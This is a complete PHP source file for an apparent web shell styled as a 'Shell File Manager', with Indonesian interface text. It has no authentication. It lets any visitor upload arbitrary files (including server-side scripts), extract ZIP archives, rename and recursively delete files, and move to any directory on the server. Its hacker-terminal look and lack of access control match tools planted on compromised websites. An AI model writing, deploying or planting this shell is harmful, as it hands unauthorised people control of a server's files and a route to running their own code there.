<?php
session_start();

// Auto detect base directory
function detectBaseDir() {
    // Ambil document root
    $doc_root = $_SERVER['DOCUMENT_ROOT'];
    
    // Ambil direktori script ini berada
    $script_dir = dirname($_SERVER['SCRIPT_FILENAME']);
    
    // Coba gunakan script directory sebagai base
    if (strpos($script_dir, $doc_root) === 0) {
        return $script_dir;
    }
    
    // Jika script di luar document root, gunakan document root
    return $doc_root;
}

// Set base_dir dari session atau auto detect
if (!isset($_SESSION['base_dir'])) {
    $_SESSION['base_dir'] = detectBaseDir();
}

$base_dir = $_SESSION['base_dir'];
$current_path = isset($_SESSION['current_path']) ? $_SESSION['current_path'] : '';

if ($current_path) {
    $full_path = $base_dir . '/' . $current_path;
} else {
    $full_path = $base_dir;
}

$full_path = str_replace('//', '/', $full_path);

if (!is_dir($full_path)) {
    $_SESSION['message'] = "❌ Error: Path tidak ditemukan: " . htmlspecialchars($full_path);
    $full_path = $base_dir;
    $current_path = '';
    $_SESSION['current_path'] = '';
}

function uploadFile($file, $target_dir) {
    if ($file['error'] !== UPLOAD_ERR_OK) {
        return ['success' => false, 'message' => '❌ Error upload: ' . $file['error']];
    }
    
    $filename = basename($file['name']);
    $target_file = $target_dir . '/' . $filename;
    
    $counter = 1;
    $pathinfo = pathinfo($target_file);
    while (file_exists($target_file)) {
        $target_file = $pathinfo['dirname'] . '/' . $pathinfo['filename'] . '_' . $counter . '.' . $pathinfo['extension'];
        $counter++;
    }
    
    if (move_uploaded_file($file['tmp_name'], $target_file)) {
        return ['success' => true, 'message' => "✅ Upload Success: " . basename($target_file)];
    } else {
        return ['success' => false, 'message' => '❌ Upload Failed: Cek izin folder'];
    }
}

function uploadAndExtractZip($file, $target_dir) {
    if ($file['error'] !== UPLOAD_ERR_OK) {
        return ['success' => false, 'message' => '❌ Error upload: ' . $file['error']];
    }
    
    $file_extension = strtolower(pathinfo($file['name'], PATHINFO_EXTENSION));
    if ($file_extension !== 'zip') {
        return ['success' => false, 'message' => '❌ File harus berekstensi .zip'];
    }
    
    $zip = new ZipArchive();
    if ($zip->open($file['tmp_name']) === TRUE) {
        if ($zip->extractTo($target_dir)) {
            $zip->close();
            
            $file_count = 0;
            $files = scandir($target_dir);
            foreach ($files as $item) {
                if ($item !== '.' && $item !== '..') {
                    $file_count++;
                }
            }
            
            return ['success' => true, 'message' => "✅ Extract Success: " . $file_count . " file diekstrak ke " . basename($target_dir)];
        } else {
            $zip->close();
            return ['success' => false, 'message' => '❌ Extract Failed: Cek izin folder'];
        }
    } else {
        return ['success' => false, 'message' => '❌ Gagal membuka file ZIP'];
    }
}

function deleteFileOrFolder($path) {
    if (!file_exists($path)) return false;
    
    if (!is_writable($path)) {
        return false;
    }
    
    if (is_dir($path)) {
        $items = scandir($path);
        foreach ($items as $item) {
            if ($item !== '.' && $item !== '..') {
                $item_path = $path . '/' . $item;
                if (!deleteFileOrFolder($item_path)) {
                    return false;
                }
            }
        }
        return rmdir($path);
    } else {
        return unlink($path);
    }
}

function createFolder($path) {
    if (!is_dir($path)) {
        return mkdir($path, 0755, true);
    }
    return false;
}

function renameItem($old_path, $new_name) {
    $new_path = dirname($old_path) . '/' . $new_name;
    if (file_exists($new_path)) {
        return ['success' => false, 'message' => '❌ Rename Failed: Nama sudah digunakan'];
    }
    if (rename($old_path, $new_path)) {
        return ['success' => true, 'message' => '✅ Rename Success: ' . basename($old_path) . ' → ' . $new_name];
    }
    return ['success' => false, 'message' => '❌ Rename Failed: Cek izin'];
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $action = $_POST['action'] ?? '';
    $target_dir = $full_path;
    
    if ($action === 'create_folder') {
        $folder_name = trim($_POST['folder_name'] ?? '');
        if ($folder_name) {
            $new_folder = $target_dir . '/' . $folder_name;
            if (createFolder($new_folder)) {
                $_SESSION['message'] = "✅ Folder Created: " . htmlspecialchars($folder_name);
            } else {
                $_SESSION['message'] = "❌ Folder Failed: Mungkin sudah ada atau izin";
            }
        }
    } elseif ($action === 'rename') {
        $old_name = $_POST['old_name'] ?? '';
        $new_name = trim($_POST['new_name'] ?? '');
        if ($old_name && $new_name) {
            $old_path = $target_dir . '/' . $old_name;
            $result = renameItem($old_path, $new_name);
            $_SESSION['message'] = $result['message'];
        }
    } elseif ($action === 'change_path') {
        $new_base = $_POST['base_path'] ?? '';
        if ($new_base && is_dir($new_base)) {
            $_SESSION['base_dir'] = $new_base;
            $_SESSION['current_path'] = '';
            $_SESSION['message'] = "✅ CD Success: " . htmlspecialchars($new_base);
            header('Location: ' . $_SERVER['PHP_SELF']);
            exit;
        } else {
            $_SESSION['message'] = "❌ Path tidak valid: " . htmlspecialchars($new_base);
        }
    } elseif (isset($_FILES['file_upload'])) {
        $upload_type = $_POST['upload_type'] ?? 'normal';
        
        if ($upload_type === 'extract') {
            $result = uploadAndExtractZip($_FILES['file_upload'], $target_dir);
        } else {
            $result = uploadFile($_FILES['file_upload'], $target_dir);
        }
        $_SESSION['message'] = $result['message'];
    }
    
    $redirect_url = $_SERVER['PHP_SELF'];
    if ($current_path) {
        $redirect_url .= '?path=' . urlencode($current_path);
    }
    header('Location: ' . $redirect_url);
    exit;
}

if (isset($_GET['delete'])) {
    $item = basename($_GET['delete']);
    $path = $full_path . '/' . $item;
    
    if (deleteFileOrFolder($path)) {
        $_SESSION['message'] = "✅ Delete Success: " . htmlspecialchars($item);
    } else {
        $_SESSION['message'] = "❌ Delete Failed: " . htmlspecialchars($item) . " (Cek izin)";
    }
    
    header('Location: ' . $_SERVER['PHP_SELF'] . ($current_path ? '?path=' . urlencode($current_path) : ''));
    exit;
}

if (isset($_GET['path'])) {
    $new_path = trim($_GET['path'], '/');
    $test_path = $base_dir . '/' . $new_path;
    if (is_dir($test_path)) {
        $_SESSION['current_path'] = $new_path;
    }
    header('Location: ' . $_SERVER['PHP_SELF']);
    exit;
}

if (isset($_GET['back'])) {
    $parent = dirname($current_path);
    if ($parent === '.') {
        $parent = '';
    }
    $_SESSION['current_path'] = $parent;
    header('Location: ' . $_SERVER['PHP_SELF']);
    exit;
}

if (isset($_GET['home'])) {
    $_SESSION['current_path'] = '';
    header('Location: ' . $_SERVER['PHP_SELF']);
    exit;
}

$items = [];
$can_read = is_readable($full_path);
if ($can_read) {
    $items = scandir($full_path);
    if ($items !== false) {
        $items = array_diff($items, ['.', '..']);
    } else {
        $items = [];
    }
}

$pwd_display = $full_path;
?>

<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Shell File Manager</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        
        body {
            font-family: 'Courier New', monospace;
            background: #0c0c0c;
            min-height: 100vh;
            padding: 20px;
            color: #00ff00;
        }
        
        .container {
            max-width: 1400px;
            margin: 0 auto;
            background: #1a1a1a;
            border-radius: 10px;
            padding: 25px;
            border: 1px solid #333;
            box-shadow: 0 0 30px rgba(0,255,0,0.05);
        }
        
        .terminal-header {
            border-bottom: 1px solid #333;
            padding-bottom: 15px;
            margin-bottom: 20px;
        }
        
        .terminal-title {
            display: flex;
            justify-content: space-between;
            align-items: center;
            flex-wrap: wrap;
            gap: 10px;
        }
        
        .terminal-title h1 {
            font-size: 20px;
            color: #00ff00;
            font-weight: normal;
        }
        
        .terminal-title h1 span {
            color: #ff6b6b;
        }
        
        .pwd-display {
            background: #0c0c0c;
            padding: 8px 15px;
            border-radius: 5px;
            border: 1px solid #333;
            font-size: 14px;
            color: #ffd93d;
            display: flex;
            align-items: center;
            gap: 10px;
            flex-wrap: wrap;
        }
        
        .pwd-display .label {
            color: #6c757d;
        }
        
        .pwd-display .path {
            color: #4ecdc4;
            word-break: break-all;
        }
        
        .pwd-display .home-link {
            color: #ff6b6b;
            cursor: pointer;
            text-decoration: none;
            padding: 2px 10px;
            border: 1px solid #ff6b6b;
            border-radius: 3px;
            font-size: 12px;
            transition: all 0.3s;
        }
        
        .pwd-display .home-link:hover {
            background: #ff6b6b;
            color: #1a1a1a;
        }
        
        .message {
            padding: 10px 15px;
            border-radius: 5px;
            margin-bottom: 15px;
            background: #0c0c0c;
            border-left: 3px solid #00ff00;
            color: #00ff00;
            animation: slideDown 0.3s ease;
            font-size: 14px;
        }
        
        .message.error {
            border-left-color: #ff6b6b;
            color: #ff6b6b;
        }
        
        @keyframes slideDown {
            from { opacity: 0; transform: translateY(-10px); }
            to { opacity: 1; transform: translateY(0); }
        }
        
        .nav-bar {
            display: flex;
            gap: 8px;
            flex-wrap: wrap;
            margin-bottom: 20px;
            padding: 10px;
            background: #0c0c0c;
            border-radius: 5px;
            border: 1px solid #333;
        }
        
        .nav-bar .btn {
            padding: 6px 15px;
            border: 1px solid #333;
            border-radius: 3px;
            background: transparent;
            color: #00ff00;
            cursor: pointer;
            font-family: 'Courier New', monospace;
            font-size: 13px;
            transition: all 0.3s;
            text-decoration: none;
        }
        
        .nav-bar .btn:hover {
            background: #00ff00;
            color: #1a1a1a;
            border-color: #00ff00;
        }
        
        .nav-bar .btn-primary {
            border-color: #00ff00;
            color: #00ff00;
        }
        
        .nav-bar .btn-primary:hover {
            background: #00ff00;
            color: #1a1a1a;
        }
        
        .nav-bar .btn-danger {
            border-color: #ff6b6b;
            color: #ff6b6b;
        }
        
        .nav-bar .btn-danger:hover {
            background: #ff6b6b;
            color: #1a1a1a;
        }
        
        .nav-bar .btn-warning {
            border-color: #ffd93d;
            color: #ffd93d;
        }
        
        .nav-bar .btn-warning:hover {
            background: #ffd93d;
            color: #1a1a1a;
        }
        
        .nav-bar .btn-success {
            border-color: #4ecdc4;
            color: #4ecdc4;
        }
        
        .nav-bar .btn-success:hover {
            background: #4ecdc4;
            color: #1a1a1a;
        }
        
        .nav-bar .btn-secondary {
            border-color: #6c757d;
            color: #6c757d;
        }
        
        .upload-section {
            display: grid;
            grid-template-columns: 1fr 1fr 1fr;
            gap: 15px;
            margin-bottom: 20px;
            padding: 15px;
            background: #0c0c0c;
            border-radius: 5px;
            border: 1px solid #333;
        }
        
        @media (max-width: 992px) {
            .upload-section {
                grid-template-columns: 1fr 1fr;
            }
        }
        
        @media (max-width: 600px) {
            .upload-section {
                grid-template-columns: 1fr;
            }
        }
        
        .upload-box {
            border: 1px solid #333;
            padding: 15px;
            border-radius: 5px;
            background: #1a1a1a;
        }
        
        .upload-box h3 {
            font-size: 14px;
            font-weight: normal;
            color: #00ff00;
            margin-bottom: 10px;
        }
        
        .upload-box .badge {
            font-size: 11px;
            padding: 2px 8px;
            border-radius: 3px;
            background: #333;
            color: #00ff00;
            display: inline-block;
            margin-bottom: 10px;
        }
        
        .upload-box .badge.green { color: #4ecdc4; border-color: #4ecdc4; }
        .upload-box .badge.yellow { color: #ffd93d; border-color: #ffd93d; }
        .upload-box .badge.red { color: #ff6b6b; border-color: #ff6b6b; }
        
        .file-input-wrapper {
            position: relative;
            overflow: hidden;
            display: inline-block;
            width: 100%;
        }
        
        .file-input-wrapper input[type="file"] {
            position: absolute;
            left: 0;
            top: 0;
            opacity: 0;
            width: 100%;
            height: 100%;
            cursor: pointer;
        }
        
        .form-group {
            margin-bottom: 8px;
        }
        
        .form-group input {
            width: 100%;
            padding: 6px 10px;
            background: #0c0c0c;
            border: 1px solid #333;
            border-radius: 3px;
            color: #00ff00;
            font-family: 'Courier New', monospace;
            font-size: 13px;
        }
        
        .form-group input:focus {
            outline: none;
            border-color: #00ff00;
        }
        
        .form-group input::placeholder {
            color: #444;
        }
        
        .btn-sm {
            padding: 4px 10px;
            font-size: 11px;
        }
        
        .file-list {
            margin-top: 20px;
        }
        
        .file-list-header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 10px;
            padding: 8px 15px;
            background: #0c0c0c;
            border-radius: 5px;
            border: 1px solid #333;
            font-size: 13px;
            color: #6c757d;
        }
        
        .file-list-header .count {
            color: #00ff00;
        }
        
        .file-grid {
            display: grid;
            grid-template-columns: repeat(auto-fill, minmax(200px, 1fr));
            gap: 8px;
        }
        
        .file-item {
            background: #0c0c0c;
            border: 1px solid #333;
            border-radius: 5px;
            padding: 12px;
            text-align: center;
            transition: all 0.3s;
            position: relative;
        }
        
        .file-item:hover {
            border-color: #00ff00;
            transform: translateY(-2px);
            box-shadow: 0 5px 20px rgba(0,255,0,0.05);
        }
        
        .file-item.folder-item {
            border-color: #1a3a1a;
            cursor: pointer;
        }
        
        .file-item.folder-item:hover {
            border-color: #00ff00;
            background: #0a1a0a;
        }
        
        .file-icon {
            font-size: 36px;
            margin-bottom: 5px;
        }
        
        .file-name {
            font-size: 12px;
            color: #00ff00;
            word-break: break-all;
            margin-bottom: 3px;
        }
        
        .file-name .rename-form {
            display: flex;
            gap: 3px;
            margin-top: 5px;
        }
        
        .file-name .rename-form input {
            flex: 1;
            padding: 2px 5px;
            background: #0c0c0c;
            border: 1px solid #333;
            border-radius: 3px;
            color: #00ff00;
            font-family: 'Courier New', monospace;
            font-size: 11px;
        }
        
        .file-name .rename-form input:focus {
            outline: none;
            border-color: #00ff00;
        }
        
        .file-size {
            font-size: 11px;
            color: #6c757d;
            margin-bottom: 5px;
        }
        
        .file-actions {
            display: flex;
            justify-content: center;
            gap: 3px;
            flex-wrap: wrap;
            margin-top: 5px;
        }
        
        .file-actions .btn {
            padding: 2px 8px;
            font-size: 10px;
            border: 1px solid #333;
            border-radius: 3px;
            background: transparent;
            color: #6c757d;
            cursor: pointer;
            text-decoration: none;
            font-family: 'Courier New', monospace;
            transition: all 0.3s;
        }
        
        .file-actions .btn:hover {
            background: #00ff00;
            color: #1a1a1a;
            border-color: #00ff00;
        }
        
        .file-actions .btn-danger:hover {
            background: #ff6b6b;
            border-color: #ff6b6b;
            color: #1a1a1a;
        }
        
        .file-actions .btn-primary:hover {
            background: #4ecdc4;
            border-color: #4ecdc4;
            color: #1a1a1a;
        }
        
        .file-info {
            font-size: 10px;
            color: #444;
            margin-top: 3px;
        }
        
        .empty-state {
            text-align: center;
            padding: 40px 20px;
            color: #444;
        }
        
        .empty-state .icon {
            font-size: 48px;
            margin-bottom: 10px;
            opacity: 0.5;
        }
        
        .path-changer {
            display: flex;
            gap: 5px;
            flex: 1;
        }
        
        .path-changer input {
            flex: 1;
            padding: 6px 10px;
            background: #0c0c0c;
            border: 1px solid #333;
            border-radius: 3px;
            color: #00ff00;
            font-family: 'Courier New', monospace;
            font-size: 13px;
            min-width: 200px;
        }
        
        .path-changer input:focus {
            outline: none;
            border-color: #00ff00;
        }
        
        .path-changer input::placeholder {
            color: #444;
        }
        
        .action-buttons {
            display: flex;
            gap: 5px;
            flex-wrap: wrap;
        }
        
        ::-webkit-scrollbar {
            width: 8px;
            height: 8px;
        }
        
        ::-webkit-scrollbar-track {
            background: #1a1a1a;
        }
        
        ::-webkit-scrollbar-thumb {
            background: #333;
            border-radius: 4px;
        }
        
        ::-webkit-scrollbar-thumb:hover {
            background: #00ff00;
        }
        
        <?php 
        if (isset($_SESSION['message'])) {
            $is_error = strpos($_SESSION['message'], '❌') !== false;
            echo '.message { display: block; }';
            if ($is_error) {
                echo '.message { border-left-color: #ff6b6b; color: #ff6b6b; }';
            }
            unset($_SESSION['message']);
        }
        ?>
    </style>
</head>
<body>
    <div class="container">
        <div class="terminal-header">
            <div class="terminal-title">
                <h1>┌─[ <span>Shell</span> ]─[ <span>File Manager</span> ]</h1>
                <div class="pwd-display">
                    <span class="label">PWD:</span>
                    <span class="path"><?php echo htmlspecialchars($pwd_display); ?></span>
                    <a href="?home=1" class="home-link">[ Home ]</a>
                </div>
            </div>
        </div>
        
        <?php if (isset($_SESSION['message'])): ?>
            <div class="message <?php echo strpos($_SESSION['message'], '❌') !== false ? 'error' : ''; ?>" id="message">
                <?php echo htmlspecialchars($_SESSION['message']); ?>
                <?php unset($_SESSION['message']); ?>
            </div>
        <?php endif; ?>
        
        <div class="nav-bar">
            <div class="action-buttons">
                <a href="?<?php echo $current_path ? 'back=1' : ''; ?>" class="btn <?php echo $current_path ? '' : 'btn-secondary'; ?>" <?php echo !$current_path ? 'style="opacity:0.3;cursor:default;"' : ''; ?>>
                    ⬅ Back
                </a>
                <a href="?" class="btn btn-primary">🏠 Root</a>
            </div>
            
            <form method="POST" class="path-changer">
                <input type="text" name="base_path" placeholder="/path/to/directory" 
                       value="<?php echo htmlspecialchars($base_dir); ?>">
                <input type="hidden" name="action" value="change_path">
                <button type="submit" class="btn btn-success">CD</button>
            </form>
        </div>
        
        <div class="upload-section">
            <div class="upload-box">
                <h3>📤 Upload</h3>
                <span class="badge">ke <?php echo $current_path ?: 'root'; ?></span>
                <form action="" method="POST" enctype="multipart/form-data">
                    <input type="hidden" name="action" value="upload">
                    <input type="hidden" name="upload_type" value="normal">
                    <div class="form-group">
                        <div class="file-input-wrapper">
                            <button type="button" class="btn btn-primary" style="width:100%;">Pilih File</button>
                            <input type="file" name="file_upload" id="file_upload_normal" required>
                        </div>
                    </div>
                    <div id="file_name_normal" style="font-size:11px;color:#444;margin-bottom:8px;">Belum ada</div>
                    <button type="submit" class="btn btn-primary" style="width:100%;">Upload</button>
                </form>
            </div>
            
            <div class="upload-box">
                <h3>📦 Upload & Extract</h3>
                <span class="badge green">ZIP → Folder</span>
                <form action="" method="POST" enctype="multipart/form-data">
                    <input type="hidden" name="action" value="upload">
                    <input type="hidden" name="upload_type" value="extract">
                    <div class="form-group">
                        <div class="file-input-wrapper">
                            <button type="button" class="btn btn-success" style="width:100%;">Pilih ZIP</button>
                            <input type="file" name="file_upload" id="file_upload_extract" accept=".zip" required>
                        </div>
                    </div>
                    <div id="file_name_extract" style="font-size:11px;color:#444;margin-bottom:8px;">Belum ada</div>
                    <button type="submit" class="btn btn-success" style="width:100%;">Upload & Extract</button>
                </form>
            </div>
            
            <div class="upload-box">
                <h3>📁 New Folder</h3>
                <span class="badge yellow">mkdir</span>
                <form action="" method="POST">
                    <input type="hidden" name="action" value="create_folder">
                    <div class="form-group">
                        <input type="text" name="folder_name" placeholder="folder_name" required>
                    </div>
                    <button type="submit" class="btn btn-warning" style="width:100%;">Buat Folder</button>
                </form>
            </div>
        </div>
        
        <div class="file-list">
            <div class="file-list-header">
                <span>📂 Listing: <span style="color:#00ff00;"><?php echo $current_path ?: 'root'; ?></span></span>
                <span class="count"><?php echo count($items); ?> items</span>
            </div>
            
            <?php if (!$can_read): ?>
                <div class="empty-state">
                    <div class="icon">🔒</div>
                    <h3>Permission Denied</h3>
                    <p>Tidak bisa membaca folder: <?php echo htmlspecialchars($full_path); ?></p>
                </div>
            <?php elseif (empty($items)): ?>
                <div class="empty-state">
                    <div class="icon">📭</div>
                    <h3>Empty Directory</h3>
                    <p>Upload file atau buat folder baru</p>
                </div>
            <?php else: ?>
                <div class="file-grid">
                    <?php 
                    usort($items, function($a, $b) use ($full_path) {
                        $a_is_dir = is_dir($full_path . '/' . $a);
                        $b_is_dir = is_dir($full_path . '/' . $b);
                        if ($a_is_dir && !$b_is_dir) return -1;
                        if (!$a_is_dir && $b_is_dir) return 1;
                        return strcasecmp($a, $b);
                    });
                    
                    foreach ($items as $item): 
                        $item_path = $full_path . '/' . $item;
                        $is_dir = is_dir($item_path);
                        $is_readable = is_readable($item_path);
                        $is_writable = is_writable($item_path);
                        $icon = $is_dir ? '📁' : '📄';
                        
                        if (!$is_readable) {
                            $icon = $is_dir ? '🔒' : '🔒';
                        }
                        
                        $size = $is_dir ? 'DIR' : formatSize(filesize($item_path));
                        $created = date('d M Y H:i', filectime($item_path));
                        $perms = substr(sprintf('%o', fileperms($item_path)), -4);
                        $is_link = is_link($item_path);
                        
                        if ($is_link) {
                            $icon = '🔗';
                        }
                    ?>
                        <div class="file-item <?php echo $is_dir ? 'folder-item' : ''; ?>" 
                             <?php if ($is_dir && $is_readable): ?>
                             onclick="window.location='?path=<?php echo urlencode($current_path ? $current_path . '/' . $item : $item); ?>'"
                             <?php endif; ?>>
                            <div class="file-icon"><?php echo $icon; ?></div>
                            <div class="file-name">
                                <?php echo htmlspecialchars(strlen($item) > 20 ? substr($item, 0, 20) . '...' : $item); ?>
                                
                                <?php if ($is_writable && !$is_dir && !$is_link): ?>
                                <form method="POST" class="rename-form" onsubmit="return confirm('Rename this file?')">
                                    <input type="hidden" name="action" value="rename">
                                    <input type="hidden" name="old_name" value="<?php echo htmlspecialchars($item); ?>">
                                    <input type="text" name="new_name" placeholder="new name" value="<?php echo htmlspecialchars($item); ?>">
                                    <button type="submit" class="btn btn-sm" style="padding:2px 5px;font-size:9px;">↻</button>
                                </form>
                                <?php endif; ?>
                            </div>
                            <div class="file-size"><?php echo $size; ?></div>
                            <div class="file-info">
                                <?php echo $created; ?> • <?php echo $perms; ?>
                            </div>
                            <?php if ($is_readable): ?>
                            <div class="file-actions">
                                <?php if (!$is_dir && !$is_link): ?>
                                    <a href="download.php?file=<?php echo urlencode($current_path ? $current_path . '/' . $item : $item); ?>" class="btn btn-primary">↓</a>
                                <?php endif; ?>
                                <?php if ($is_writable): ?>
                                    <a href="?delete=<?php echo urlencode($item); ?><?php echo $current_path ? '&path=' . urlencode($current_path) : ''; ?>" 
                                       class="btn btn-danger" 
                                       onclick="return confirm('Delete <?php echo htmlspecialchars($item); ?>?')">×</a>
                                <?php endif; ?>
                            </div>
                            <?php endif; ?>
                        </div>
                    <?php endforeach; ?>
                </div>
            <?php endif; ?>
        </div>
    </div>
    
    <script>
        document.getElementById('file_upload_normal').addEventListener('change', function(e) {
            document.getElementById('file_name_normal').textContent = e.target.files[0] ? e.target.files[0].name : 'Belum ada';
        });
        
        document.getElementById('file_upload_extract').addEventListener('change', function(e) {
            document.getElementById('file_name_extract').textContent = e.target.files[0] ? e.target.files[0].name : 'Belum ada';
        });
        
        setTimeout(function() {
            const msg = document.getElementById('message');
            if (msg) {
                msg.style.opacity = '0';
                setTimeout(function() { msg.style.display = 'none'; }, 300);
            }
        }, 5000);
    </script>
</body>
</html>

<?php
function formatSize($bytes) {
    if ($bytes >= 1073741824) {
        return number_format($bytes / 1073741824, 2) . ' GB';
    } elseif ($bytes >= 1048576) {
        return number_format($bytes / 1048576, 2) . ' MB';
    } elseif ($bytes >= 1024) {
        return number_format($bytes / 1024, 2) . ' KB';
    } elseif ($bytes > 1) {
        return $bytes . ' B';
    } elseif ($bytes == 1) {
        return '1 B';
    } else {
        return '0 B';
    }
}
?>